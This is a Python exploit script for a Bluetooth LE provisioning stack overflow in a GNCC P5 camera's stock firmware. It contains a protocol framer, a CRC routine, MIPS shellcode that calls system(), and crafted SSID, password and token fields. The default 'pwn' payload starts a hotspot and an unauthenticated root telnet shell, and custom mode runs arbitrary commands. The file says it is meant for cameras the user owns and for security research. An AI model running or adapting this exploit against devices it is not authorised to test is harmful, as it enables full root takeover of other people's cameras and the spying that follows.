#!/usr/bin/env python3
"""
GNCC P5, Ingenic T23N revision (stock firmware Gwell gv_ipc 7.1.68, BLE name "osaio-xxxx-xxx")
Bluetooth LE provisioning stack overflow -> arbitrary command execution as root.

STATUS: unfinished platform port, NOT wired into the tool.  The protocol and payload builders work
offline (see --dry-run / simulate), and the bug was verified in an emulation of the stock parser,
but the addresses have not been confirmed on a real T23N unit.  The Anyka AK3918AV130 revision
(this repository's main target) is fully supported; this file is a starting point for the Ingenic
one.  It is intentionally standalone: it does not import or get imported by the tool.

For use on cameras you own.  Addresses are for firmware build Sep 10 2025 (gv_ipc 7.1.68).

How the camera is reached
  In pairing mode this model advertises over BLE (open_ap_mode = 0 for model GP5_T6S8A3, so
  there is no Wi-Fi hotspot).  Service 3e3d1158-5656-4217-b715-266f37eb5000:
    ...5001 write      app -> camera frames: 70 <flags> <seq> <len> <subcmd> <crc16 hi> <crc16 lo> <payload>
    ...5002 indicate   camera -> app (acks, Wi-Fi AP list)
  subcmd 0x01 = Wi-Fi SSID (<=32), 0x02 = password (0 or 5..32), 0x05 = token (<=27, must
  contain ':'), 0xA0 = apply, 0xA1 = send Wi-Fi AP list.  The BLE address is the Wi-Fi MAC + 1.

The bug
  The worker thread builds  '{"s":"<ssid>","p":"<psw>","t":"<token>"}'  on its stack and hands it
  to _ic_provisioning_parse_pair_info(), which derives every field length from the distance
  between markers (first occurrence) and then does
      memcpy(sp+0x28, out+0x88, strlen(out+0x88))      <- 16-byte local, no bound, no canary
  A password of the form  ","t":"...  puts the token marker inside the password, so the "token"
  runs from pwd+7 to the '"}' in the token: 25 + 7 + 15 = 47 bytes exactly.  The saved return
  address is overwritten by token[12..14] while its top byte stays 0x00.

The payload
  The three bytes are made the address of the camera's own token buffer (0x008921e0), so the
  parser returns straight into attacker bytes stored there.  The first 12 token bytes are MIPS
  instructions without NUL bytes:
      lw $t9,-0x73d4($gp)   ; system (GOT slot, $gp is still valid)
      jalr $t9
      addiu $a0,$sp,0x7b0   ; delay slot: a0 = the composed string on the stack
  i.e. system(<composed string>).  Only printable text is used as shell input:
      line 1 = the SSID, line 2 = the password after the fixed JSON glue, which the shell
      sees as one "command not found" word followed by ';'.

usage:
  python gncc_p5_ble_pwn.py probe                 # ask for the Wi-Fi list, print raw replies
  python gncc_p5_ble_pwn.py poc                   # proof: hijacked thread runs "sleep 45"
  python gncc_p5_ble_pwn.py pwn                   # hotspot p5 / 12345678 (192.168.1.1) + root telnet
  python gncc_p5_ble_pwn.py custom "line1" "line2"
  python gncc_p5_ble_pwn.py --dry-run pwn
"""
import asyncio
import sys
import time

try:
    from bleak import BleakClient
except ImportError:                 # module imported only for its payload builders (no BLE needed)
    BleakClient = None

DEFAULT_ADDR = ''                            # BLE address = Wi-Fi MAC + 1; pass --addr (no device ID is baked in)
UUID_WRITE = '3e3d1158-5656-4217-b715-266f37eb5001'
UUID_INDICATE = '3e3d1158-5656-4217-b715-266f37eb5002'
UUID_NOTIFY = '3e3d1158-5656-4217-b715-266f37eb5003'

G = 0x00940000                               # base of the firmware's global state block (.bss):
                                             # the value in the GOT slot read by  lw $v0,-0x7fa0($gp)
TOKEN_BUF = G + 0x21E0                       # where sub-command 0x05 stores the token
GP = 0x008A45E0
SYSTEM_GOT = -0x73D4                         # lw $t9,-0x73d4($gp) as used at 0x0047a100
STRING_OFF = 0x7B0                           # composed string = $sp+0x7b0 when the parser returns

SUB_SSID, SUB_PWD, SUB_TOKEN, SUB_APPLY, SUB_AP_LIST = 0x01, 0x02, 0x05, 0xA0, 0xA1

# CRC-16 table used by ble_smt_received() (ipc @ 0x7a8c30): crc = tbl[(crc ^ b) & 0xff] ^ (crc >> 8), result = ~crc
_CRC_HEX = (
    '0000,1189,2312,329b,4624,57ad,6536,74bf,8c48,9dc1,af5a,bed3,ca6c,dbe5,e97e,f8f7,'
    '1081,0108,3393,221a,56a5,472c,75b7,643e,9cc9,8d40,bfdb,ae52,daed,cb64,f9ff,e876,'
    '2102,308b,0210,1399,6726,76af,4434,55bd,ad4a,bcc3,8e58,9fd1,eb6e,fae7,c87c,d9f5,'
    '3183,200a,1291,0318,77a7,662e,54b5,453c,bdcb,ac42,9ed9,8f50,fbef,ea66,d8fd,c974,'
    '4204,538d,6116,709f,0420,15a9,2732,36bb,ce4c,dfc5,ed5e,fcd7,8868,99e1,ab7a,baf3,'
    '5285,430c,7197,601e,14a1,0528,37b3,263a,decd,cf44,fddf,ec56,98e9,8960,bbfb,aa72,'
    '6306,728f,4014,519d,2522,34ab,0630,17b9,ef4e,fec7,cc5c,ddd5,a96a,b8e3,8a78,9bf1,'
    '7387,620e,5095,411c,35a3,242a,16b1,0738,ffcf,ee46,dcdd,cd54,b9eb,a862,9af9,8b70,'
    '8408,9581,a71a,b693,c22c,d3a5,e13e,f0b7,0840,19c9,2b52,3adb,4e64,5fed,6d76,7cff,'
    '9489,8500,b79b,a612,d2ad,c324,f1bf,e036,18c1,0948,3bd3,2a5a,5ee5,4f6c,7df7,6c7e,'
    'a50a,b483,8618,9791,e32e,f2a7,c03c,d1b5,2942,38cb,0a50,1bd9,6f66,7eef,4c74,5dfd,'
    'b58b,a402,9699,8710,f3af,e226,d0bd,c134,39c3,284a,1ad1,0b58,7fe7,6e6e,5cf5,4d7c,'
    'c60c,d785,e51e,f497,8028,91a1,a33a,b2b3,4a44,5bcd,6956,78df,0c60,1de9,2f72,3efb,'
    'd68d,c704,f59f,e416,90a9,8120,b3bb,a232,5ac5,4b4c,79d7,685e,1ce1,0d68,3ff3,2e7a,'
    'e70e,f687,c41c,d595,a12a,b0a3,8238,93b1,6b46,7acf,4854,59dd,2d62,3ceb,0e70,1ff9,'
    'f78f,e606,d49d,c514,b1ab,a022,92b9,8330,7bc7,6a4e,58d5,495c,3de3,2c6a,1ef1,0f78'
)
CRC_TABLE = [int(x, 16) for x in _CRC_HEX.split(',')]


def crc16(data: bytes) -> int:
    crc = 0
    for b in data:
        crc = CRC_TABLE[(b ^ crc) & 0xFF] ^ (crc >> 8)
    return (~crc) & 0xFFFF


def frame(subcmd: int, payload: bytes, seq: int = 1, ack: bool = False) -> bytes:
    assert 1 <= len(payload) <= 255
    c = crc16(payload)
    return bytes((0x70, 0x04 if ack else 0x00, seq & 0xFF, len(payload), subcmd, c >> 8, c & 0xFF)) + payload


def compose(ssid: bytes, pwd: bytes, token: bytes) -> bytes:
    """What the worker thread builds with sprintf()."""
    return b'{"s":"' + ssid + b'","p":"' + pwd + b'","t":"' + token + b'"}'


def shellcode_instructions() -> bytes:
    """12 NUL-free MIPS instructions' worth of payload: system(<composed string at $sp+0x7b0>)."""
    lw = 0x8F990000 | (SYSTEM_GOT & 0xFFFF)            # lw $t9, off($gp)   -> system (GOT slot)
    jalr = 0x0320F809                                  # jalr $t9
    addiu = 0x27A40000 | (STRING_OFF & 0xFFFF)         # addiu $a0, off($sp)   (delay slot)
    return lw.to_bytes(4, 'little') + jalr.to_bytes(4, 'little') + addiu.to_bytes(4, 'little')


def shellcode_token(target: int = TOKEN_BUF, code: bytes = None) -> bytes:
    """Token = 12 payload bytes + the 3 bytes that overwrite the saved return address + '"}' + ':'.

    The parser looks for `"}` (the closing quote and brace of the JSON string) to find the end of the
    token, so putting `"}` inside the token at byte 15 stops the copy after exactly 47 bytes.
    `target` is the address those 3 bytes must encode (top byte 0x00 is the one already there).
    `code` defaults to the shellcode; pass b'A' * 12 for an all-printable token (benign tests).
    """
    code = shellcode_instructions() if code is None else code
    token = code + target.to_bytes(4, 'little')[:3] + b'"}:'      # 12 + 3 (saved ra) + '"}' + ':' = 18
    assert len(token) == 18 and 0 not in token and token.index(b'"}') == 15
    return token


# ic_provosioning_ble_mode_parse_pair_info(), its own epilogue:  lw $ra,0x784($sp) ... jr $ra ; addiu $sp,0x788
# Entering here returns to the worker loop exactly as if the handler had returned - cannot crash.
RET_EPILOGUES = (0x004A78E4, 0x004A7B7C, 0x004A7C08)
RET_EPILOGUE = 0x004A7B7C       # bytes 7c 7b 4a: printable, so the whole token can be printable
TARGET = TOKEN_BUF              # where the parser is made to return to


def exploit_fields(line1: str, line2: str, target: int = TOKEN_BUF, raw_ssid: bytes = None,
                   code: bytes = None) -> tuple:
    """line1: shell line stored in the SSID (<=29 chars, ends the line).  line2: <=22 chars."""
    if any(ch in line1 + line2 for ch in '"}:\\\n$`'):
        raise SystemExit('commands must not contain " } : backslash, newline, $ or backquote')
    if len(line1) > 29 or len(line2) > 22:
        raise SystemExit('line1 max 29 chars (%d), line2 max 22 chars (%d)' % (len(line1), len(line2)))
    # the JSON opens a quote before the SSID: '";' closes it and ends the junk word, then line1 runs
    ssid = raw_ssid if raw_ssid is not None else b'";' + line1.encode() + b' ' * (29 - len(line1)) + b'\n'   # 32 bytes
    # same for the password: its first byte is '"' so the shell is outside quotes at the ';'
    pwd = b'","t":";' + line2.encode() + b' #' + b'x' * (22 - len(line2))   # 32 bytes
    assert len(pwd) == 32 and (raw_ssid is not None or len(ssid) == 32)
    return ssid, pwd, shellcode_token(target, code)


PWD_NONEMPTY = b'123456789,"t":"'       # fake token marker 9 bytes in: the Wi-Fi password parses as "12345678"


def exploit_fields2(line1: str, line2: str, target: int = TOKEN_BUF, raw_ssid: bytes = None) -> tuple:
    """Variant whose parsed Wi-Fi password is NOT empty.

    With exploit_fields() the password field parses to an empty string, and the firmware's NORMAL
    pairing flow crashes on that by itself - so a crash proves nothing.  Here the marker sits 9 bytes
    into the password, the flow survives, and:
        app dies within a second      -> the return address was really hijacked
        failure report ~99 s later    -> it was not (and the report shows what the parser stored)

    SSID    : '";' + line1 (<=29 chars) + padding + newline                 shell line 1
    password: PWD_NONEMPTY + 17 filler bytes                               Wi-Fi password = 12345678
    token   : '";' + line2 (<=17 chars) + ';' + 3 return-address bytes + '"}' + ';#'   (27 bytes)
              In the composed string the token is inside quotes until its first '"'; what follows is
              shell line 2: a junk word, then line2, then a comment hiding the binary bytes.
    (The camera only needs a ':' in the token to report success; it stores and applies it either way.)
    """
    if any(ch in line1 + line2 for ch in '"}:\\\n$`'):
        raise SystemExit('commands must not contain " } : backslash, newline, $ or backquote')
    if len(line1) > 29 or len(line2) > 17:
        raise SystemExit('line1 max 29 chars (%d), line2 max 17 chars (%d)' % (len(line1), len(line2)))
    if any(ch in line2 for ch in ';#'):
        raise SystemExit('line2 must not contain ; or #')
    ssid = raw_ssid if raw_ssid is not None else b'";' + line1.encode() + b' ' * (29 - len(line1)) + b'\n'
    pwd = PWD_NONEMPTY + b'x' * (32 - len(PWD_NONEMPTY))                          # 32 bytes, no ':' in the filler
    token = (b'";' + line2.encode().ljust(17) + b';' + target.to_bytes(4, 'little')[:3] + b'"};#')
    assert len(pwd) == 32 and len(token) == 27 and 0 not in token and token.index(b'"}') == 23
    return ssid, pwd, token


def simulate(ssid: bytes, pwd: bytes, token: bytes) -> int:
    """Re-implement _ic_provisioning_parse_pair_info() on a fake stack; return the new saved ra."""
    s = compose(ssid, pwd, token)
    p_s, p_p, p_t = s.find(b'"s":"'), s.find(b',"p":"'), s.find(b',"t":"')
    p_end = s.find(b'"}', p_t) if p_t >= 0 else -1      # the parser searches for '"}', not '}'
    if min(p_s, p_p, p_t, p_end) < 0:
        print('  simulate: parse error before any copy')
        return -1
    ln = lambda p: len(s) - p
    ssid_len = ln(p_s) - 6 - ln(p_p)
    psw_len = ln(p_p) - 7 - ln(p_t)
    tok_len = ln(p_t) - 6 - ln(p_end)
    print('  simulate: string=%d bytes  ssid_len=%d psw_len=%d tok_len=%d' % (len(s), ssid_len, psw_len, tok_len))
    if min(ssid_len, psw_len, tok_len) < 0 or ssid_len > 0x21 or psw_len > 0x57:
        print('  simulate: BAD LENGTHS - the firmware would crash or corrupt memory')
        return -2
    pair = bytearray(0x110)
    pair[0:ssid_len] = s[p_s + 5:p_s + 5 + ssid_len]
    pair[0x21:0x21 + psw_len] = s[p_p + 6:p_p + 6 + psw_len]
    pair[0x88:0x88 + tok_len] = s[p_t + 6:p_t + 6 + tok_len]
    n = bytes(pair[0x88:]).index(0) if 0 in pair[0x88:] else len(pair) - 0x88     # strlen(out+0x88)
    stack = bytearray(0x58)
    stack[0x28:0x28 + n] = pair[0x88:0x88 + n]                                       # the overflow
    ra = int.from_bytes(stack[0x54:0x58], 'little')
    print('  simulate: strlen(out+0x88)=%d  saved ra -> 0x%08x (token buffer is 0x%08x)' % (n, ra, TOKEN_BUF))
    return ra


class Camera:
    def __init__(self, addr: str):
        self.drop_time = None                 # when the camera dropped the link (event, not polling)
        self.client = BleakClient(addr, disconnected_callback=self._dropped)
        self.seq = 0
        self.rx = []

    def _dropped(self, _client):
        self.drop_time = time.monotonic()
        if not getattr(self, 'closing', False):
            print('  [%s] link dropped by the camera' % time.strftime('%H:%M:%S'), flush=True)

    async def __aenter__(self):
        await self.client.connect()
        self.chr = {c.uuid.lower(): c for c in self.client.services.characteristics.values()}
        for u in (UUID_INDICATE, UUID_NOTIFY):
            if u in self.chr:
                await self.client.start_notify(self.chr[u], self._on_rx)
        return self

    async def __aexit__(self, *exc):
        self.closing = True
        try:
            await self.client.disconnect()
        except Exception:  # noqa: BLE001
            pass

    def _on_rx(self, _sender, data: bytearray):
        self.rx.append((time.monotonic(), bytes(data)))

    async def send(self, subcmd: int, payload: bytes, ack: bool = False):
        self.seq += 1
        await self.client.write_gatt_char(self.chr[UUID_WRITE], frame(subcmd, payload, self.seq, ack), response=True)

    async def drain(self, seconds: float, label: str = '', show: bool = True):
        n0 = len(self.rx)
        await asyncio.sleep(seconds)
        got = self.rx[n0:]
        print('  [%s] %d indication(s) in %.1fs' % (label, len(got), seconds))
        if show:
            for _t, d in got:
                print('      ' + d.hex(' '))
        return got

    async def exploit(self, fields, settle: float = 3.0):
        ssid, pwd, token = fields
        await self.send(SUB_SSID, ssid)
        await self.send(SUB_PWD, pwd)
        await self.send(SUB_TOKEN, token)
        await asyncio.sleep(settle)             # let the data cache settle before the bytes are executed
        await self.send(SUB_APPLY, b'\x01')     # worker thread picks this up within a second
        print('  [%s] "apply" sent' % time.strftime('%H:%M:%S'), flush=True)


def ap_entries(msgs):
    return [d for _t, d in msgs if len(d) >= 10 and d[4] == SUB_AP_LIST and d[3] > 2]


DEFAULT_LINE1 = 'wifi ap p5 12345678'          # /app/bin is on PATH: camera hotspot "p5", WPA2 "12345678"
DEFAULT_LINE2 = 'telnetd -f -l/bin/sh'        # root shell in the foreground (blocks forever)


PRIMER = (b'NoSuchNet5g', b'12345678', b'uid:abc')     # an ordinary pairing message


async def liveness_probes(cam: 'Camera', t_apply: float, delays=(0.1, 1.5, 3.0, 5.0)) -> None:
    """Writes that need an acknowledgment, started at known moments after "apply" and read later.

    A live BLE host answers in well under a second.  The writes are not awaited directly because on a
    dead link they only end with the disconnect event, which must not delay the other probes.
    """
    tasks = []
    for delay in delays:
        await asyncio.sleep(max(0.0, t_apply + delay - time.monotonic()))
        if cam.drop_time:
            break
        cam.seq += 1
        tasks.append((delay, asyncio.ensure_future(cam.client.write_gatt_char(
            cam.chr[UUID_WRITE], frame(SUB_SSID, PRIMER[0], cam.seq), response=True))))
    await asyncio.sleep(max(0.0, t_apply + 6.5 - time.monotonic()))
    for delay, task in tasks:
        if task.done() and task.exception() is None:
            state = 'acknowledged'
        elif task.done():
            state = 'failed (%s)' % type(task.exception()).__name__
        else:
            state = 'NO acknowledgment'
        print('  probe sent at +%.1fs: %s' % (delay, state), flush=True)


async def primed(addr: str, fields: tuple, benign: bool) -> int:
    """Two pairing messages.

    1. An ordinary one.  It is handled by the firmware's normal path, which memset()s the stack area
       right behind the pair struct - including the single byte the overflow's copy length depends on.
    2. The payload.
    """
    async with Camera(addr) as cam:
        print('connected (1/2) - ordinary pairing message, to prepare the worker thread\'s stack')
        await cam.exploit(PRIMER)
    t1 = time.monotonic()
    print('  waiting for the camera to come back from its Wi-Fi attempt ...', flush=True)
    await reach_again(addr, t1, want_list=False)
    await asyncio.sleep(12.0)                 # let the Wi-Fi attempt time out
    async with Camera(addr) as cam:
        print('connected (2/2) - payload')
        await cam.exploit(fields)
        t_apply = time.monotonic()
        if benign:
            await liveness_probes(cam, t_apply)
        else:
            await asyncio.sleep(2.0)
    return await reach_again(addr, t_apply, want_list=benign)


async def reach_again(addr: str, t_apply: float, want_list: bool = True) -> int:
    """Release our connection, then find out WHEN the camera is reachable again and whether it answers.

    Immediately  -> the camera only dropped the link (app alive).  ~25-30 s -> the app was restarted.
    """
    async def try_once():
        async with Camera(addr) as cam:
            print('  camera reachable again %.1f s after "apply"' % (time.monotonic() - t_apply), flush=True)
            cam.seq += 1
            await asyncio.wait_for(cam.client.write_gatt_char(
                cam.chr[UUID_WRITE], frame(SUB_SSID, PRIMER[0], cam.seq), response=True), 3.0)
            print('  BLE host acknowledged a write %.1f s after "apply"' % (time.monotonic() - t_apply), flush=True)
            if want_list:
                cam.seq += 1
                await asyncio.wait_for(cam.send(SUB_AP_LIST, b'\x01', ack=True), 5.0)
                got = ap_entries(await cam.drain(8, 'AP list', show=False))
                print('  Wi-Fi list request answered: %d entries' % len(got))

    deadline = time.monotonic() + 70
    attempt = 0
    while time.monotonic() < deadline:
        attempt += 1
        try:
            await asyncio.wait_for(try_once(), 30.0)
            return 0
        except Exception as e:  # noqa: BLE001
            if attempt % 4 == 1:
                print('  [%s] not reachable yet (%s)' % (time.strftime('%H:%M:%S'), type(e).__name__), flush=True)
            await asyncio.sleep(0.5)
    print('  camera not reachable again within 70 s')
    return 1


async def run(mode: str, addr: str, line1: str, line2: str) -> int:
    benign = mode in ('ret', 'quiet', 'prime')  # return address -> the handler's own epilogue (cannot crash)
    if mode == 'prime':
        return await primed(addr, exploit_fields(line1, line2, TARGET, raw_ssid=PRIMER[0], code=b'A' * 12), True)
    if mode == 'pwn2':
        return await primed(addr, exploit_fields(line1, line2, TARGET), False)
    t_apply = time.monotonic()
    async with Camera(addr) as cam:
        print('connected to', addr)
        if mode == 'probe':
            await cam.send(SUB_AP_LIST, b'\x01', ack=True)
            await cam.drain(8, 'AP list')
            return 0
        measured = benign or mode == 'normal'
        before = []
        if mode in ('poc', 'ret'):             # 'quiet' deliberately does NOT scan the Wi-Fi list first
            await cam.send(SUB_AP_LIST, b'\x01', ack=True)
            before = ap_entries(await cam.drain(8, 'AP list before', show=(mode == 'ret')))
        if mode == 'normal':
            fields = PRIMER                                              # an ordinary pairing message
        else:
            fields = exploit_fields(line1, line2, TARGET, raw_ssid=(PRIMER[0] if benign else None),
                                    code=(b'A' * 12 if benign else None))
        if mode == 'diag':
            # one frame at a time, each acknowledged, so a rejected field is visible
            for name, sub, data in zip(('ssid', 'pwd', 'token'), (SUB_SSID, SUB_PWD, SUB_TOKEN), fields):
                await cam.send(sub, data, ack=True)
                acks = [d for _t, d in await cam.drain(0.7, 'ack ' + name, show=False)
                        if len(d) >= 9 and d[0] == 0x70 and d[1] == 2 and d[3] == 2 and d[4] == sub]
                print('    %-5s ack: %s  (status byte %s)' % (
                    name, acks[0].hex(' ') if acks else 'NONE', acks[0][8] if acks else '-'))
            await asyncio.sleep(2.0)
            await cam.send(SUB_APPLY, b'\x01', ack=True)
            t_apply = time.monotonic()
            await cam.drain(1.5, 'ack apply', show=False)
        else:
            await cam.exploit(fields)
            t_apply = time.monotonic()
            print('  "apply" sent' if mode != 'normal' else '  ordinary pairing message applied')
            if measured:
                await liveness_probes(cam, t_apply)
            else:
                await asyncio.sleep(1.5)
    if mode == 'poc':
        return await poc_check(addr, before)
    if measured:
        return await reach_again(addr, t_apply)
    if mode == 'diag':
        return await timeline(addr, t_apply)
    if mode == 'timeline':
        return await timeline(addr, t_apply, 60.0)
    return 0


async def timeline(addr: str, t0: float, seconds: float = 45.0) -> int:
    """Sample whether the camera advertises, once a second: a restart of its app shows up as a gap."""
    from bleak import BleakScanner

    print('  visibility after "apply" (1 s samples):')
    seen = []
    while time.monotonic() - t0 < seconds:
        done = asyncio.Event()
        rssi = []

        def cb(device, adv):
            if 'osaio' in ((adv.local_name or '') + (device.name or '')).lower():
                rssi.append(adv.rssi)
                done.set()

        scanner = BleakScanner(cb)
        await scanner.start()
        try:
            await asyncio.wait_for(done.wait(), 1.0)
        except asyncio.TimeoutError:
            pass
        await scanner.stop()
        seen.append(bool(rssi))
        print('    %5.1fs %s' % (time.monotonic() - t0, 'visible' if rssi else '--- not seen ---'), flush=True)
        await asyncio.sleep(0.3)
    gaps, run = [], 0
    for v in seen + [True]:
        if not v:
            run += 1
        elif run:
            gaps.append(run)
            run = 0
    print('  summary: %d samples, %d unseen; longest gap %d s' % (len(seen), seen.count(False), max(gaps or [0])))
    return 0


async def poc_check(addr: str, before) -> int:
    """The camera drops the link after "apply"; reconnect and see whether the worker thread still answers."""
    for attempt in range(6):
        try:
            async with Camera(addr) as cam:
                await cam.send(SUB_AP_LIST, b'\x01', ack=True)
                after = ap_entries(await cam.drain(10, 'AP list after', show=False))
                print('AP-list entries: before=%d after=%d' % (len(before), len(after)))
                print('=> code execution confirmed (worker thread is running our command)'
                      if before and not after else '=> no hijack observed (thread answers normally)')
                return 0
        except Exception as e:  # noqa: BLE001
            print('  reconnect attempt %d failed: %s' % (attempt + 1, str(e)[:120]))
            await asyncio.sleep(4)
    print('=> camera not reachable over BLE (it may have crashed and be restarting)')
    return 1


def main() -> int:
    import argparse
    ap = argparse.ArgumentParser(description='GNCC P5 BLE provisioning overflow -> root')
    ap.add_argument('--addr', default=DEFAULT_ADDR, help='camera BLE address (Wi-Fi MAC + 1)')
    ap.add_argument('--dry-run', action='store_true', help='only build and simulate the payload')
    ap.add_argument('--target', default=None, help='address the 3 token bytes must encode (default: token buffer)')
    ap.add_argument('mode', nargs='?', default='probe',
                    choices=['probe', 'poc', 'pwn', 'custom', 'diag', 'timeline', 'ret', 'quiet', 'normal',
                             'prime', 'pwn2'])
    ap.add_argument('cmds', nargs='*', help='custom mode: line1 (<=29 chars) [line2 (<=22 chars)]')
    a = ap.parse_args()
    global TARGET
    if a.target:
        TARGET = int(a.target, 0)
    line1, line2 = DEFAULT_LINE1, DEFAULT_LINE2
    if a.mode in ('poc', 'timeline'):
        line1, line2 = 'sleep 45', 'true'
    elif a.mode in ('ret', 'quiet', 'prime'):
        line1, line2, TARGET = 'true', 'true', RET_EPILOGUE
    elif a.mode == 'diag':
        line1, line2 = 'sleep 30', 'reboot'
    elif a.mode == 'custom':
        line1 = a.cmds[0] if a.cmds else 'true'
        line2 = a.cmds[1] if len(a.cmds) > 1 else 'true'
    if a.mode == 'normal':
        print('SSID   : %r\npassword: %r\ntoken  : %r' % (b'NoSuchNet5g', b'12345678', b'uid:abc'))
    elif a.mode != 'probe':
        fields = exploit_fields(line1, line2, TARGET, raw_ssid=(b'NoSuchNet5g' if a.mode in ('ret', 'quiet') else None),
                                code=(b'A' * 12 if a.mode in ('ret', 'quiet') else None))
        print('SSID   : %r' % fields[0])
        print('password: %r' % fields[1])
        print('token  : %s' % fields[2].hex(' '))
        s = compose(*fields)
        print('script seen by the shell (from sp+0x7b0): %r' % s)
        ra = simulate(*fields)
        if ra != TARGET:
            print('simulation does not produce the intended return address - aborting')
            return 1
    if a.dry_run:
        return 0
    if not a.addr:
        print("pass --addr <BLE address> (the camera's BLE address is its Wi-Fi MAC + 1);",
              'the main tool finds it automatically', sep='\n', file=sys.stderr)
        return 2
    return asyncio.run(run(a.mode, a.addr, line1, line2))


if __name__ == '__main__':
    sys.exit(main())
